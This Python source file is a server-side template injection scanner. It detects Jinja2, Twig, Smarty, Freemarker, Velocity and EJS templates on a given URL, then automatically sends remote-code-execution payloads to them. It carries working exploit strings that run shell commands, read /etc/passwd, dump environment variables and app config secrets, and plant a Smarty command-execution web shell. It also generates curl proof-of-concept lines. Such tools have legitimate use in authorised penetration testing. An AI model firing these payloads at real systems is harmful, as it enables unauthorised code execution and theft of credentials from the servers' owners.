#!/usr/bin/env python3
"""
SSTI (Server-Side Template Injection) Scanner (v6.0) - OPTIMIZED
Tests for template injection in Jinja2, Twig, Smarty, Freemarker, etc.
"""

import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import re
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, urlunparse

class SSTIScanner:
    """Scanner for Server-Side Template Injection vulnerabilities"""

    def __init__(self, url, output_dir):
        self.url = url
        self.output_dir = output_dir
        self.session = requests.Session()
        
        # OPTIMIZED: Connection pooling and fast timeouts
        retry_strategy = Retry(total=1, backoff_factor=0.1)
        adapter = HTTPAdapter(pool_connections=10, pool_maxsize=20, max_retries=retry_strategy)
        self.session.mount('http://', adapter)
        self.session.mount('https://', adapter)
        
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.vulnerabilities = []
        self.detected_engine = None
        
        # OPTIMIZED: Reduced timeouts for faster scanning
        self.timeout_fast = 3  # For detection (was 5-10)
        self.timeout_test = 5  # For injection tests (was 10)

    # Template engine detection and payloads
    TEMPLATE_ENGINES = {
        'jinja2': {
            'detection_payloads': ['{{7*7}}', '{{7*\'7\'}}', '{{ 7*7 }}'],
            'detection_results': ['49', '7777777'],
            'exploit_payloads': [
                "{{config}}",
                "{{self}}",
                "{{request}}",
                "{{''.__class__.__mro__[1].__subclasses__()}}",
                "{{config.items()}}",
                # ADVANCED: Sandbox bypass payloads
                "{{lipsum.__globals__['os'].popen('id').read()}}",
                "{{cycler.__init__.__globals__.os.popen('id').read()}}",
                "{{joiner.__init__.__globals__.os.popen('id').read()}}",
                "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
            ],
            'rce_payload': "{{lipsum.__globals__['os'].popen('cat /etc/passwd').read()}}",
            'secret_extraction': [
                "{{config.__class__.__init__.__globals__['os'].environ}}",
                "{{get_flashed_messages.__globals__['current_app'].config}}"
            ],
            'indicators': ['jinja', 'flask', 'django-jinja']
        },
        'twig': {
            'detection_payloads': ['{{7*7}}', '{{ 7*7 }}', '{{7*\'7\'}}'],
            'detection_results': ['49', '7777777'],
            'exploit_payloads': [
                "{{_self}}",
                "{{_self.env}}",
                "{{dump(app)}}",
                "{{app.request.server.all|join(',')}}",
            ],
            'rce_payload': "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}",
            'indicators': ['twig', 'symfony']
        },
        'smarty': {
            'detection_payloads': ['{7*7}', '{$smarty.version}'],
            'detection_results': ['49', 'Smarty'],
            'exploit_payloads': [
                '{$smarty.version}',
                '{$smarty.config_vars}',
                '{php}echo `id`;{/php}',
            ],
            'rce_payload': '{php}system($_GET[\'cmd\']);{/php}',
            'indicators': ['smarty']
        },
        'freemarker': {
            'detection_payloads': ['${7*7}', '<#assign ex="freemarker">'],
            'detection_results': ['49', 'freemarker'],
            'exploit_payloads': [
                '${7*7}',
                '<#assign ex="freemarker">${ex}',
                '${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve(\'/etc/passwd\').toURL().openStream().readAllBytes()?join(",")}',
            ],
            'rce_payload': '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
            'indicators': ['freemarker', 'apache freemarker']
        },
        'velocity': {
            'detection_payloads': ['#set($x=7*7)$x', '${{7*7}}'],
            'detection_results': ['49'],
            'exploit_payloads': [
                '#set($x=7*7)$x',
                '$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")',
            ],
            'rce_payload': '#set($str=$class.inspect("java.lang.String").type)\n#set($chr=$class.inspect("java.lang.Character").type)\n#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))',
            'indicators': ['velocity', 'apache velocity']
        },
        'ejs': {
            'detection_payloads': ['<%= 7*7 %>', '<%- 7*7 %>'],
            'detection_results': ['49'],
            'exploit_payloads': [
                '<%= 7*7 %>',
                '<%= process.env %>',
                '<%= global.process.mainModule.require(\'child_process\').execSync(\'id\') %>',
            ],
            'rce_payload': '<%= global.process.mainModule.require(\'child_process\').execSync(\'cat /etc/passwd\') %>',
            'indicators': ['ejs', 'express']
        }
    }

    def scan(self):
        """Main SSTI scanning function"""
        print(f"[*] Starting SSTI vulnerability scan for {self.url}")

        try:
            # Detect template engine
            self.detect_template_engine()

            # Find injection points
            injection_points = self.find_injection_points()

            if not injection_points:
                print("[i] No injection points found for SSTI testing")
                return []

            # Test SSTI on each injection point
            for point in injection_points:
                self.test_ssti_injection(point)

            # Generate report
            self.generate_report()

        except Exception as e:
            print(f"[!] Error in SSTI scanning: {e}")

        return self.vulnerabilities

    def detect_template_engine(self):
        """Try to detect which template engine is being used with polyglot payloads (tplmap method)"""
        print("[*] Detecting template engine...")

        try:
            # Test polyglot payloads first (faster multi-engine detection)
            polyglot_tests = [
                {'payload': '{{7*7}}', 'expected': '49', 'engines': ['jinja2', 'twig']},
                {'payload': '${7*7}', 'expected': '49', 'engines': ['freemarker', 'velocity']},
                {'payload': '<%= 7*7 %>', 'expected': '49', 'engines': ['ejs']},
                {'payload': '{7*7}', 'expected': '49', 'engines': ['smarty']}
            ]
            
            for test in polyglot_tests:
                try:
                    test_url = urljoin(self.url, f'/?test={test["payload"]}')
                    resp = self.session.get(test_url, timeout=self.timeout_fast, verify=False)
                    if test['expected'] in resp.text:
                        for engine in test['engines']:
                            if engine in self.TEMPLATE_ENGINES:
                                self.detected_engine = engine
                                print(f"[+] Detected via polyglot: {engine}")
                                return
                except:
                    pass
            
            # Check headers and response
            resp = self.session.get(self.url, timeout=self.timeout_fast, verify=False)
            headers = resp.headers
            content = resp.text.lower()

            # Check Server header
            server = headers.get('Server', '').lower()
            x_powered_by = headers.get('X-Powered-By', '').lower()

            # Check for indicators in headers and content
            for engine, config in self.TEMPLATE_ENGINES.items():
                for indicator in config['indicators']:
                    if indicator in content or indicator in server or indicator in x_powered_by:
                        self.detected_engine = engine
                        print(f"[+] Detected template engine: {engine}")
                        return

            # Try to trigger an error to see template engine
            error_url = urljoin(self.url, '/nonexistent_page_12345')
            resp = self.session.get(error_url, timeout=5, verify=False)
            error_content = resp.text.lower()

            for engine, config in self.TEMPLATE_ENGINES.items():
                for indicator in config['indicators']:
                    if indicator in error_content:
                        self.detected_engine = engine
                        print(f"[+] Detected template engine from error: {engine}")
                        return

            print("[i] Could not detect specific template engine, testing all")

        except Exception as e:
            print(f"[!] Error detecting template engine: {e}")

    def find_injection_points(self):
        """Find potential SSTI injection points"""
        print("[*] Finding injection points...")

        injection_points = []

        try:
            # Parse URL for GET parameters
            parsed = urlparse(self.url)
            if parsed.query:
                params = parse_qs(parsed.query)
                for param in params.keys():
                    injection_points.append({
                        'type': 'GET',
                        'parameter': param,
                        'url': self.url
                    })

            # Common vulnerable parameters
            test_params = ['name', 'username', 'email', 'message', 'comment', 'search', 'query', 'q']
            for param in test_params:
                test_url = f"{self.url}?{param}=test"
                injection_points.append({
                    'type': 'GET',
                    'parameter': param,
                    'url': test_url
                })

            print(f"[+] Found {len(injection_points)} potential injection points")

        except Exception as e:
            print(f"[!] Error finding injection points: {e}")

        return injection_points

    def test_ssti_injection(self, point):
        """Test a specific injection point for SSTI"""
        
        # Determine which engines to test
        engines_to_test = [self.detected_engine] if self.detected_engine else list(self.TEMPLATE_ENGINES.keys())

        for engine in engines_to_test:
            config = self.TEMPLATE_ENGINES[engine]

            # Test detection payloads first
            for i, payload in enumerate(config['detection_payloads']):
                try:
                    # Inject payload
                    if point['type'] == 'GET':
                        parsed = urlparse(point['url'])
                        params = parse_qs(parsed.query)
                        params[point['parameter']] = [payload]
                        
                        new_query = urlencode(params, doseq=True)
                        test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                             parsed.params, new_query, parsed.fragment))
                        
                        resp = self.session.get(test_url, timeout=5, verify=False)

                        # Check if payload executed
                        expected_results = config['detection_results']
                        if any(result in resp.text for result in expected_results):
                            print(f"[!] SSTI vulnerability found: {engine} template injection")

                            # Try RCE payload
                            rce_result = self.test_rce_payload(point, config['rce_payload'])

                            severity = 'CRITICAL' if rce_result else 'HIGH'
                            desc = f'{engine.upper()} template injection detected'
                            if rce_result:
                                desc += ' with RCE capability'

                            # Generate PoC
                            poc_lines = [
                                f"# Test SSTI detection:",
                                f'curl "{test_url}"',
                                f"",
                                f"# Exploit payloads:"
                            ]

                            for exploit in config['exploit_payloads'][:3]:
                                exploit_params = params.copy()
                                exploit_params[point['parameter']] = [exploit]
                                exploit_query = urlencode(exploit_params, doseq=True)
                                exploit_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                                        parsed.params, exploit_query, parsed.fragment))
                                poc_lines.append(f'curl "{exploit_url}"')

                            self.vulnerabilities.append({
                                'type': f'SSTI ({engine.upper()})',
                                'severity': severity,
                                'description': desc,
                                'url': test_url,
                                'parameter': point['parameter'],
                                'payload': payload,
                                'template_engine': engine,
                                'recommendation': 'Never pass user input directly to template rendering. Use parameterized templates.',
                                'verification': '\n'.join(poc_lines)
                            })

                            # Don't test more engines for this point
                            return

                except Exception as e:
                    pass

    def test_rce_payload(self, point, rce_payload):
        """Test if RCE is possible through SSTI"""
        try:
            if point['type'] == 'GET':
                parsed = urlparse(point['url'])
                params = parse_qs(parsed.query)
                params[point['parameter']] = [rce_payload]
                
                new_query = urlencode(params, doseq=True)
                test_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path,
                                     parsed.params, new_query, parsed.fragment))
                
                resp = self.session.get(test_url, timeout=5, verify=False)

                # Check for command execution indicators
                rce_indicators = ['root:', 'uid=', 'gid=', '/bin', '/usr/bin']
                if any(indicator in resp.text for indicator in rce_indicators):
                    print(f"[!!] RCE confirmed through SSTI")
                    return True

        except Exception as e:
            pass

        return False

    def generate_report(self):
        """Generate SSTI scan report"""
        import json
        report_file = f"{self.output_dir}/ssti_scan.json"

        report = {
            'url': self.url,
            'detected_engine': self.detected_engine,
            'vulnerabilities': self.vulnerabilities
        }

        try:
            with open(report_file, 'w') as f:
                json.dump(report, f, indent=2)
            print(f"[+] SSTI scan report saved: {report_file}")
        except Exception as e:
            print(f"[!] Error saving report: {e}")

if __name__ == '__main__':
    import sys

    if len(sys.argv) < 2:
        print("Usage: python3 ssti_scanner.py <url> [output_dir]")
        sys.exit(1)

    url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else '.'

    if not url.startswith('http'):
        url = f'https://{url}'

    scanner = SSTIScanner(url, output_dir)
    vulnerabilities = scanner.scan()

    print(f"\n[*] Found {len(vulnerabilities)} SSTI vulnerabilities")
